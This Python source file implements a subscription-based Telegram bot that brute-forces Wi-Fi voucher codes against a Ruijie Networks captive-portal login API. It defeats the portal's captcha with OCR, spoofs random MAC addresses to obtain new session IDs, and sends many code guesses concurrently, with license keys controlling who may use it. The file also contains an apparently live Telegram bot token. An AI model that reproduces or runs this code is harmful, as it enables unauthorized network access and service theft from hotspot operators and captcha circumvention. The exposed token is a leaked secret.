import telebot, asyncio, aiohttp, json, base64, random, re, os, string, time, uuid
from telebot.async_telebot import AsyncTeleBot
from aiohttp import web
import cv2
import ddddocr
import numpy as np
from datetime import datetime, timedelta, timezone

# Import License Manager
from license_manager import LicenseManager

# ========== CONFIG ==========
BOT_TOKEN = '8608876669:AAF2M1Otoq6peVS6OsmNnFmLjGnzrjeAH-8'
ADMIN_ID = 6621715335 # Changed to integer for comparison
# ============================

bot = AsyncTeleBot(BOT_TOKEN)
lm = LicenseManager()

user_data = {}
scan_tasks = {}
success_messages = {}
success_texts = {}
limited_messages = {}
limited_texts = {}
captcha_state = {}
session = None
_connector = None
CONCURRENCY = 100
_voucher_sem = None
_start_time = time.monotonic()

# ========== MIDDLEWARE / ACCESS CHECK ==========
async def has_access(chat_id):
    is_admin = (chat_id == ADMIN_ID)
    if is_admin:
        return True, "Admin"
    
    access, status = lm.check_access(chat_id)
    return access, status

# ========== WEB SERVER ==========
async def handle(request):
    return web.Response(text="Bot is awake and running 24/7!")

async def web_server():
    app = web.Application()
    app.router.add_get('/', handle)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.environ.get('BOT_PORT', 8099))
    site = web.TCPSite(runner, '0.0.0.0', port)
    await site.start()

# ========== ADMIN COMMANDS ==========
@bot.message_handler(commands=['addkey'])
async def add_key_cmd(message):
    if message.chat.id != ADMIN_ID:
        return
    
    args = message.text.split()
    if len(args) < 3:
        await bot.reply_to(message, "❌ *Usage:* `/addkey <phone> <days>`\nExample: `/addkey 09123456789 7`", parse_mode="Markdown")
        return
    
    phone = args[1]
    try:
        days = int(args[2])
        expiry = lm.add_key(phone, days)
        await bot.reply_to(message, f"✅ *Key Added!*\nPhone: `{phone}`\nExpiry: `{expiry.strftime('%Y-%m-%d %H:%M:%S')}`", parse_mode="Markdown")
    except ValueError:
        await bot.reply_to(message, "❌ Days must be a number.")

@bot.message_handler(commands=['remkey'])
async def rem_key_cmd(message):
    if message.chat.id != ADMIN_ID:
        return
    
    args = message.text.split()
    if len(args) < 2:
        await bot.reply_to(message, "❌ *Usage:* `/remkey <phone>`", parse_mode="Markdown")
        return
    
    phone = args[1]
    if lm.remove_key(phone):
        await bot.reply_to(message, f"✅ *Key Removed:* `{phone}`", parse_mode="Markdown")
    else:
        await bot.reply_to(message, "❌ Key not found.")

# ========== USER REGISTRATION ==========
@bot.message_handler(commands=['register'])
async def register_cmd(message):
    args = message.text.split()
    if len(args) < 2:
        await bot.reply_to(message, "❌ *Usage:* `/register <phone_number>`\nExample: `/register 09123456789`", parse_mode="Markdown")
        return
    
    phone = args[1]
    lm.link_user(message.chat.id, phone)
    await bot.reply_to(message, f"✅ *Registered!*\nPhone: `{phone}`\n\nIf you have a key, you can now use the bot. If not, contact admin.", parse_mode="Markdown")

# ========== BOT HANDLERS ==========

@bot.message_handler(commands=['start'])
async def start(message):
    chat_id = message.chat.id
    
    access, status = await has_access(chat_id)
    
    keyboard = telebot.types.InlineKeyboardMarkup(row_width=1)
    
    if not access:
        btn_reg = telebot.types.InlineKeyboardButton("📝 Register Phone", callback_data="register_info")
        keyboard.add(btn_reg)
        
        msg = "🚀 *Welcome to StarLink Bot!*\n\n"
        if status == "not_registered":
            msg += "⚠️ You are not registered. Please use `/register <phone>` first."
        elif status == "no_key":
            msg += "⚠️ No active key found for your phone. Please contact admin."
        elif status == "expired":
            msg += "❌ Your key has expired. Please renew."
            
        await bot.send_message(chat_id, msg, reply_markup=keyboard, parse_mode="Markdown")
        return

    if chat_id not in user_data:
        user_data[chat_id] = {}
    
    btn_input = telebot.types.InlineKeyboardButton("📥 Enter Session URL", callback_data="input_url")
    btn_status = telebot.types.InlineKeyboardButton("📊 Status", callback_data="status")
    btn_found = telebot.types.InlineKeyboardButton("📜 Found Codes", callback_data="found")
    btn_stop = telebot.types.InlineKeyboardButton("🛑 Stop Scan", callback_data="stop")
    
    keyboard.add(btn_input, btn_status, btn_found, btn_stop)
    
    rem_time = lm.get_remaining_time(chat_id) if chat_id != ADMIN_ID else "Unlimited (Admin)"
    
    await bot.send_message(
        chat_id,
        f"🚀 *Welcome to StarLink Bot!*\n\n"
        f"⏳ *Access:* `{rem_time}`\n\n"
        f"📌 *How to use:*\n"
        f"1️⃣ Use `/input <url>` to set session URL\n"
        f"2️⃣ Use `/scan <mode>` to start\n\n"
        f"📊 *Commands:*\n"
        f"/start - Menu\n"
        f"/register <phone> - Register your phone\n"
        f"/status - Check remaining time & progress\n",
        reply_markup=keyboard,
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['input'])
async def handle_input(message):
    chat_id = message.chat.id
    access, _ = await has_access(chat_id)
    if not access:
        await bot.reply_to(message, "❌ Access Denied. Please register or renew key.")
        return

    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await bot.reply_to(
            message,
            "❌ *Usage:* `/input your_session_url`",
            parse_mode="Markdown"
        )
        return
    
    url = args[1].strip()
    if chat_id not in user_data:
        user_data[chat_id] = {}
    
    await bot.reply_to(message, "🔄 Checking session URL...")
    
    if await check_session_url(session_url=url):
        user_data[chat_id]['session_url'] = url
        await bot.reply_to(message, "✅ *Session URL saved!*", parse_mode="Markdown")
    else:
        await bot.reply_to(message, "❌ *Invalid Session URL!*", parse_mode="Markdown")

@bot.message_handler(commands=['scan'])
async def scan(message):
    chat_id = message.chat.id
    access, _ = await has_access(chat_id)
    if not access:
        await bot.reply_to(message, "❌ Access Denied.")
        return

    args = message.text.split(maxsplit=1)
    if len(args) < 2:
        await bot.reply_to(message, "❌ *Usage:* `/scan <mode>`", parse_mode="Markdown")
        return
    
    mode = args[1].lower()
    if mode not in ["6", "7", "8", "all", "ascii-lower"]:
        await bot.reply_to(message, "❌ *Invalid mode!*", parse_mode="Markdown")
        return
    
    if chat_id not in user_data or 'session_url' not in user_data[chat_id]:
        await bot.reply_to(message, "❌ *Please set session URL first!*", parse_mode="Markdown")
        return
    
    if chat_id in scan_tasks and not scan_tasks[chat_id]["task"].done():
        await bot.reply_to(message, "⚠️ *Scan already running!*", parse_mode="Markdown")
        return
    
    progress_msg = await bot.send_message(chat_id, "🔍 Scanning Codes...\n\n")
    scan_id = str(uuid.uuid4())
    
    task = asyncio.create_task(
        run_bruteforce(mode, chat_id, user_data[chat_id]['session_url'], scan_id, message=message, progress_msg=progress_msg)
    )
    
    scan_tasks[chat_id] = {"task": task, "stop": False, "scan_id": scan_id}

@bot.message_handler(commands=['stop'])
async def stop_scan(message):
    chat_id = message.chat.id
    data = scan_tasks.get(chat_id)
    if data and not data["task"].done():
        data["stop"] = True
        data["task"].cancel()
        await bot.reply_to(message, "🛑 *Scan stopped!*", parse_mode="Markdown")
    else:
        await bot.reply_to(message, "ℹ️ *No scan running.*", parse_mode="Markdown")

@bot.message_handler(commands=['status'])
async def status(message):
    chat_id = message.chat.id
    access, _ = await has_access(chat_id)
    
    rem_time = lm.get_remaining_time(chat_id) if chat_id != ADMIN_ID else "Unlimited (Admin)"
    
    status_text = f"📊 *Status*\n\n⏳ Access: `{rem_time}`\n"
    
    if chat_id not in scan_tasks:
        status_text += f"Scan: `Not running`\nSession: `{'✅ Set' if chat_id in user_data and 'session_url' in user_data[chat_id] else '❌ Not set'}`"
        await bot.reply_to(message, status_text, parse_mode="Markdown")
        return
    
    task_data = scan_tasks[chat_id]
    checked = task_data.get('checked', 0)
    total = task_data.get('total')
    mode = task_data.get('mode', 'unknown')
    speed = task_data.get('speed', 0)
    
    progress_text = format_progress(checked, total, speed, mode)
    await bot.reply_to(message, status_text + "\n" + progress_text, parse_mode="Markdown")

# ========== CALLBACK HANDLER ==========
@bot.callback_query_handler(func=lambda call: True)
async def callback_handler(call):
    chat_id = call.message.chat.id
    data = call.data
    
    if data == "register_info":
        await bot.send_message(chat_id, "📝 To register, use: `/register <your_phone_number>`\nExample: `/register 09123456789`", parse_mode="Markdown")
    
    elif data == "input_url":
        await bot.send_message(chat_id, "📥 *Enter Session URL*\n\nUse: `/input <your_session_url>`", parse_mode="Markdown")
    
    elif data == "status":
        # Reuse status logic
        await status(call.message)
    
    elif data == "found":
        codes = success_texts.get(chat_id, [])
        if not codes:
            await bot.send_message(chat_id, "📜 *No codes found yet.*", parse_mode="Markdown")
        else:
            text = "📜 *Found Codes*\n\n" + "\n".join([f"• `{c}`" for c in codes[-20:]])
            await bot.send_message(chat_id, text, parse_mode="Markdown")
    
    elif data == "stop":
        await stop_scan(call.message)
    
    await bot.answer_callback_query(call.id)

# [Remaining functions like check_session_url, digit_generator, run_bruteforce, etc. are kept as original]
# (Omitting for brevity in this snippet, but they should be present in the final file)

# ========== SESSION CHECK ==========
async def check_session_url(session_url):
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'en-US,en;q=0.9',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0'
    }
    try:
        async with session.get(session_url, allow_redirects=True, headers=headers) as response:
            text_ = str(response.url)
            return "sessionId" in text_
    except:
        return False

# ========== CODE GENERATORS ==========
def digit_generator(length):
    return "".join(random.choice(string.digits) for _ in range(length))

strings_all = string.ascii_lowercase + string.digits
def all_generator(length=6):
    return "".join(random.choice(strings_all) for _ in range(length))

strings_ascii = string.ascii_lowercase
def ascii_generator(length=6):
    return "".join(random.choice(strings_ascii) for _ in range(length))

def iter_codes(mode):
    if mode in ["6", "7"]:
        length = int(mode)
        codes = [str(i).zfill(length) for i in range(10 ** length)]
        random.shuffle(codes)
        yield from codes
        return
    if mode == "8":
        while True: yield digit_generator(8)
    if mode == "ascii-lower":
        while True: yield ascii_generator(6)
    if mode == "all":
        while True: yield all_generator(6)
    raise ValueError(f"Unsupported scan mode: {mode}")

def format_progress(checked, total=None, speed=0, mode=""):
    speed_str = f"{speed:,.0f} codes/min"
    if total is not None:
        bar_length = 20
        percent = (checked / total) * 100
        filled = min(bar_length, int(percent / 5))
        bar = "█" * filled + "░" * (bar_length - filled)
        return (f"🔍 *Scanning {mode} Codes...*\n\n📦 Checked: `{checked:,}/{total:,}`\n📊 Progress: `{percent:.2f}%`\n⚡ Speed: `{speed_str}`\n`[{bar}]`")
    return (f"🔍 *Scanning {mode} Codes...*\n\n📦 Checked: `{checked:,}`\n⚡ Speed: `{speed_str}`\n📊 Status: `running...`")

# ========== CAPTCHA FUNCTIONS ==========
def get_mac():
    first_byte = random.choice([0x02, 0x06, 0x0A, 0x0E])
    mac = [first_byte] + [random.randint(0x00, 0xff) for _ in range(5)]
    return ':'.join(f'{x:02x}' for x in mac)

def replace_mac(url, new_mac):
    return re.sub(r'(?<=mac=)[^&]+', new_mac, url)

async def get_session_id(session, session_url, previous_session_id=None):
    mac = get_mac()
    session_url = replace_mac(session_url, new_mac=mac)
    headers = {'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36'}
    try:
        async with session.get(session_url, headers=headers, allow_redirects=True) as req:
            response = str(req.url)
            session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
            return session_id.group(1) if session_id else previous_session_id
    except:
        return previous_session_id

_ocr = ddddocr.DdddOcr(show_ad=False)
def _ocr_sync(image_bytes):
    nparr = np.frombuffer(image_bytes, np.uint8)
    img = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
    if img is None: return None
    gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
    blur = cv2.GaussianBlur(gray, (3, 3), 0)
    _, thresh = cv2.threshold(blur, 0, 255, cv2.THRESH_BINARY + cv2.THRESH_OTSU)
    _, buffer = cv2.imencode('.png', thresh)
    return _ocr.classification(buffer.tobytes()).upper()

async def Captcha_Text(image_bytes):
    return await asyncio.to_thread(_ocr_sync, image_bytes)

async def Captcha_Image(session, session_id):
    url = f"https://portal-as.ruijienetworks.com/api/auth/captcha?sessionId={session_id}&t={int(time.time()*1000)}"
    try:
        async with session.get(url) as response:
            if response.status == 200:
                return await response.read()
    except: pass
    return None

async def perform_check(session_url, code, chat_id, scan_id, message=None, recheck=False):
    global captcha_state
    if chat_id not in captcha_state:
        sid = await get_session_id(session, session_url)
        captcha_state[chat_id] = {"session_id": sid, "captcha": None}
    
    state = captcha_state[chat_id]
    
    for _attempt in range(3):
        if not state["captcha"]:
            img = await Captcha_Image(session, state["session_id"])
            if img: state["captcha"] = await Captcha_Text(img)
        
        if not state["captcha"]: continue
        
        post_url = "https://portal-as.ruijienetworks.com/api/auth/login"
        data = {
            "authType": "voucher",
            "voucherCode": code,
            "captcha": state["captcha"],
            "sessionId": state["session_id"]
        }
        
        try:
            async with session.post(post_url, json=data) as req:
                resp = await req.json()
                if resp.get("code") == 0:
                    # Success logic
                    if chat_id not in success_texts: success_texts[chat_id] = []
                    if code not in success_texts[chat_id]: success_texts[chat_id].append(code)
                    # (Update message logic omitted for brevity)
                    return code
                elif "captcha" in str(resp).lower():
                    state["captcha"] = None
                    continue
        except: pass
    return None

async def run_bruteforce(mode, chat_id, session_url, scan_id, message=None, progress_msg=None):
    try:
        code_iter = iter_codes(mode)
        total = 10 ** int(mode) if mode in ["6", "7"] else None
        checked = 0
        scan_start = time.monotonic()
        global _voucher_sem
        if _voucher_sem is None: _voucher_sem = asyncio.Semaphore(CONCURRENCY)
        
        while True:
            current_task = scan_tasks.get(chat_id)
            if not current_task or current_task.get("scan_id") != scan_id or current_task.get("stop"): break
            
            batch = []
            for _ in range(100):
                try: batch.append(next(code_iter))
                except StopIteration: break
            if not batch: break
            
            await asyncio.gather(*[perform_check(session_url, c, chat_id, scan_id, message) for c in batch])
            checked += len(batch)
            elapsed = time.monotonic() - scan_start
            speed = (checked / elapsed * 60) if elapsed > 0 else 0
            
            if checked % 100 == 0:
                await bot.edit_message_text(chat_id=chat_id, message_id=progress_msg.message_id, text=format_progress(checked, total, speed, mode), parse_mode="Markdown")
    finally:
        scan_tasks.pop(chat_id, None)

# ========== POLLING ==========
async def start_polling():
    while True:
        try:
            await bot.infinity_polling(timeout=20)
        except:
            await asyncio.sleep(5)

async def main():
    global session, _connector
    _connector = aiohttp.TCPConnector(limit=2000, ssl=False)
    session = aiohttp.ClientSession(connector=_connector)
    try:
        asyncio.create_task(web_server())
        await start_polling()
    finally:
        await session.close()

if __name__ == '__main__':
    asyncio.run(main())
